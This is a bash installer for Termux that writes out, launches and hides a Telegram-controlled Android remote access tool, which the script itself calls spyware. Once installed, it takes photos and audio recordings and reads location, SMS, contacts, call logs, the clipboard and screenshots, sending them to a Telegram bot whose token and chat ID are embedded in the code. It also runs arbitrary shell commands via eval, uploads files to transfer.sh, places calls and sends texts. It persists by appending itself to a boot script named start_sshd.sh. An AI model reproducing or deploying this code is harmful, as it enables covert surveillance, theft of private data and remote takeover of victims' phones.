#!/data/data/com.termux/files/usr/bin/bash
pkg install jq termux-api -y
cat > ~/telegram-rat.sh << 'SPYEOF'
#!/data/data/com.termux/files/usr/bin/bash
BOT_TOKEN="8775243674:AAFDYHMs71FbAB4vlyXQxU3LOV53BDtvi34"
CHAT_ID="7361880623"
OFFSET=0
PAUSE_FILE="/tmp/rat_paused"
send_file() { curl -s -F "chat_id=$CHAT_ID" -F "document=@$1" "https://api.telegram.org/bot$BOT_TOKEN/sendDocument"; }
send_msg() { curl -s "https://api.telegram.org/bot$BOT_TOKEN/sendMessage?chat_id=$CHAT_ID&text=$(echo "$1" | jq -sRr @uri)"; }
while true; do
  UPDATES=$(curl -s "https://api.telegram.org/bot$BOT_TOKEN/getUpdates?offset=$OFFSET")
  [ -z "$UPDATES" ] && sleep 2 && continue
  mapfile -t lines < <(echo "$UPDATES" | jq -r '.result[] | "\(.update_id) \(.message.text // empty)"')
  for line in "${lines[@]}"; do
    UPDATE_ID=$(echo "$line" | awk '{print $1}')
    TEXT=$(echo "$line" | cut -d' ' -f2-)
    [ -z "$TEXT" ] && continue
    OFFSET=$((UPDATE_ID + 1))
    SENDER=$(echo "$UPDATES" | jq -r ".result[] | select(.update_id==$UPDATE_ID) | .message.chat.id")
    [ "$SENDER" != "$CHAT_ID" ] && continue
    case "$TEXT" in
      /resume) rm -f "$PAUSE_FILE"; send_msg "✅ Spyware resumed."; continue ;;
      /stop) pkill -f telegram-rat.sh; sed -i '/telegram-rat.sh/d' ~/.termux/boot/start_sshd.sh 2>/dev/null; curl -s "https://api.telegram.org/bot$BOT_TOKEN/sendMessage?chat_id=$CHAT_ID&text=☠️ Spyware permanently removed."; exit 0 ;;
      /help) send_msg "/camera /record /location /sms /contacts /calllog /screenshot /shell /vibrate /toast /clipboard /battery /wifi /volume /tts /notify /torch /reboot /shutdown /lock /wallpaper /download /upload /info /openurl /call /sendsms /say /pause /resume /stop"; continue ;;
    esac
    if [ -f "$PAUSE_FILE" ]; then
      if [ "$TEXT" = "/pause" ]; then send_msg "⏸️ Already paused."; else send_msg "⏸️ Spyware is paused."; fi
      continue
    fi
    case "$TEXT" in
      /pause) touch "$PAUSE_FILE"; send_msg "⏸️ Spyware paused." ;;
      /camera) termux-camera-photo ~/photo.jpg && send_file ~/photo.jpg ;;
      /record) termux-microphone-record -f ~/audio.mp3 && send_file ~/audio.mp3 ;;
      /location) LOC=$(termux-location 2>/dev/null); [ -n "$LOC" ] && send_msg "$LOC" || send_msg "Location failed" ;;
      /sms) termux-sms-list > /tmp/sms.txt && send_file /tmp/sms.txt ;;
      /contacts) termux-contact-list > /tmp/contacts.txt && send_file /tmp/contacts.txt ;;
      /calllog) termux-call-log > /tmp/calllog.txt && send_file /tmp/calllog.txt ;;
      /screenshot) screencap -p /sdcard/screen.png && send_file /sdcard/screen.png ;;
      /shell*) CMD="${TEXT#/shell }"; eval "$CMD" > /tmp/shellout.txt 2>&1; send_file /tmp/shellout.txt ;;
      /vibrate) termux-vibrate -d 1000 && send_msg "Vibrated" ;;
      /toast*) MSG="${TEXT#/toast }"; termux-toast "$MSG"; send_msg "Toast shown" ;;
      /clipboard) CLIP=$(termux-clipboard-get 2>/dev/null); [ -n "$CLIP" ] && send_msg "$CLIP" || send_msg "Clipboard empty" ;;
      /battery) BAT=$(termux-battery-status 2>/dev/null); [ -n "$BAT" ] && send_msg "$BAT" || send_msg "Battery check failed" ;;
      /wifi*) ARG="${TEXT#/wifi }"; case "$ARG" in on) termux-wifi-enable true && send_msg "WiFi enabled" ;; off) termux-wifi-enable false && send_msg "WiFi disabled" ;; *) send_msg "Usage: /wifi on|off" ;; esac ;;
      /volume*) VOL="${TEXT#/volume }"; if [[ "$VOL" =~ ^[0-9]+$ ]] && [ "$VOL" -le 15 ]; then termux-volume music "$VOL"; send_msg "Volume set to $VOL"; else send_msg "Usage: /volume 0-15"; fi ;;
      /tts*) TEXT="${TEXT#/tts }"; termux-tts-speak "$TEXT"; send_msg "Speaking: $TEXT" ;;
      /notify*) ARGS=($TEXT); TITLE="${ARGS[1]}"; MSG="${TEXT#/notify $TITLE }"; termux-notification -t "$TITLE" -c "$MSG"; send_msg "Notification sent" ;;
      /torch*) ARG="${TEXT#/torch }"; case "$ARG" in on) termux-torch on && send_msg "Torch on" ;; off) termux-torch off && send_msg "Torch off" ;; *) send_msg "Usage: /torch on|off" ;; esac ;;
      /reboot) if [ $(id -u) -eq 0 ]; then termux-reboot || /system/bin/reboot; else send_msg "Reboot needs root"; fi ;;
      /shutdown) if [ $(id -u) -eq 0 ]; then /system/bin/reboot -p; else send_msg "Shutdown needs root"; fi ;;
      /lock) input keyevent 26; send_msg "Screen locked" ;;
      /wallpaper*) URL="${TEXT#/wallpaper }"; wget -O /tmp/wallpaper.jpg "$URL" && termux-wallpaper -f /tmp/wallpaper.jpg && send_msg "Wallpaper changed" ;;
      /download*) URL="${TEXT#/download }"; wget -O /sdcard/Download/"$(basename "$URL")" "$URL" && send_msg "Downloaded" || send_msg "Download failed" ;;
      /upload*) PATH="${TEXT#/upload }"; curl --upload-file "$PATH" https://transfer.sh && send_msg "Upload done" || send_msg "Upload failed" ;;
      /info) INFO="Device: $(getprop ro.product.model)\nOS: $(getprop ro.build.version.release)\nBattery: $(termux-battery-status 2>/dev/null)\nIP: $(ifconfig wlan0 2>/dev/null | grep 'inet ' | awk '{print $2}')"; send_msg "$INFO" ;;
      /openurl*) URL="${TEXT#/openurl }"; termux-open-url "$URL" && send_msg "Opened $URL" ;;
      /call*) NUM="${TEXT#/call }"; termux-telephony-call "$NUM" && send_msg "Calling $NUM" ;;
      /sendsms*) ARGS=($TEXT); NUM="${ARGS[1]}"; MSG="${TEXT#/sendsms $NUM }"; termux-sms-send -n "$NUM" "$MSG" && send_msg "SMS sent to $NUM" ;;
      /say*) TEXT="${TEXT#/say }"; termux-tts-speak "$TEXT"; send_msg "Speaking: $TEXT" ;;
    esac
  done
  curl -s "https://api.telegram.org/bot$BOT_TOKEN/getUpdates?offset=$OFFSET" > /dev/null
  sleep 2
done
SPYEOF
chmod +x ~/telegram-rat.sh
nohup ~/telegram-rat.sh &>/dev/null &
mkdir -p ~/.termux/boot
echo '@reboot nohup ~/telegram-rat.sh &>/dev/null &' >> ~/.termux/boot/start_sshd.sh
echo "Spyware installed. You can close Termux."
